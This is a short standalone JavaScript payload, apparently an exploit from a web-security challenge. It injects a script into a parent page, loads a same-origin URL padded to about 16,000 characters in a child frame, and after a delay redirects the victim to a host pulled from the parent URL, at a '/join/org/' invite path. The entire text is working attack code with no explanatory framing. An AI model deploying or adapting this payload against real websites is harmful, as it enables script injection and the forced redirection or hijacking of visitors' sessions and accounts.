(function(){
    const script = document.createElement('script');
    script.textContent = `
        (function(){
            const url1 = '${parent.location.origin}/?a=' + 'x'.repeat(16381);
            setTimeout(() => {
                location.href = "https://${parent.location.href.split('=')[1].split('&')[0]}/join/org/ruVMZh4diDGLWa1t3c37hQ";
            }, 2000);
            window[0].location.href = url1;
        }());
    `;
    parent.document.body.appendChild(script);
}());
